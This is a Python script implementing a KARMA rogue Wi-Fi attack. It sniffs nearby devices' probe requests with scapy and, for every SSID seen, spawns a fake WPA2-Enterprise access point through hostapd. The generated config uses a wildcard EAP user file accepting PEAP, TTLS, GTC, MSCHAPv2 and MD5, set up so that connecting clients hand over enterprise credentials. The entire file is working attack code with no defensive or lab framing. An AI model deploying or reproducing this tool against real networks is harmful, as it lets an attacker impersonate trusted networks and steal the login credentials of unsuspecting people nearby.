from scapy.all import sniff, Dot11ProbeReq, Dot11Elt
import subprocess
import os

captured_ssids = set()

def karma_handler(pkt, iface):
    if pkt.haslayer(Dot11ProbeReq):
        try:
            ssid_layer = pkt.getlayer(Dot11Elt)
            if ssid_layer.ID == 0:  # 0 is the SSID ID in 802.11 fields
                ssid = ssid_layer.info.decode("utf-8", errors="ignore").strip()
                if ssid and ssid not in captured_ssids:
                    captured_ssids.add(ssid)
                    print(f"[KARMA] Probe → SSID: '{ssid}' | MAC: {pkt.addr2}")
                    spawn_ap_for_ssid(ssid, iface)
        except Exception:
            pass

def spawn_ap_for_ssid(ssid, iface):
    base_dir = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
    cert_dir = os.path.join(base_dir, "certs")

    conf = f"""interface={iface}
driver=nl80211
ssid={ssid}
hw_mode=g
channel=6
auth_algs=3
wpa=2
wpa_key_mgmt=WPA-EAP
rsn_pairwise=CCMP
ieee8021x=1
eap_server=1
eap_user_file=/tmp/eapx.eap_user
ca_cert={os.path.join(cert_dir, 'ca.pem')}
server_cert={os.path.join(cert_dir, 'server.pem')}
private_key={os.path.join(cert_dir, 'server.key')}
logger_stdout=-1
logger_stdout_level=0
"""
    safe_ssid = ssid.replace(" ", "_").replace("/", "").replace("\\", "")
    conf_path = f"/tmp/karma_{safe_ssid}.conf"

    # Make sure eap user fallback exists
    if not os.path.exists("/tmp/eapx.eap_user"):
        with open("/tmp/eapx.eap_user", "w") as f:
            f.write('*       PEAP,TTLS,TLS,FAST\n"t"*    GTC,MSCHAPV2,MD5,TTLS-PAP    [2]\n')

    with open(conf_path, "w") as f:
        f.write(conf)

    subprocess.Popen(
        ["hostapd", conf_path],
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL
    )
    print(f"[KARMA] AP daemon spawned for '{ssid}'")

def start_karma(iface):
    print(f"\n[*] KARMA active on {iface} — listening for all probe requests...")
    print("[*] Spawning fake WPA2-Enterprise APs dynamically. Press Ctrl+C to stop.\n")
    try:
        sniff(
            iface=iface,
            prn=lambda pkt: karma_handler(pkt, iface),
            store=0
        )
    except KeyboardInterrupt:
        print("\n[*] KARMA stopped by user.")
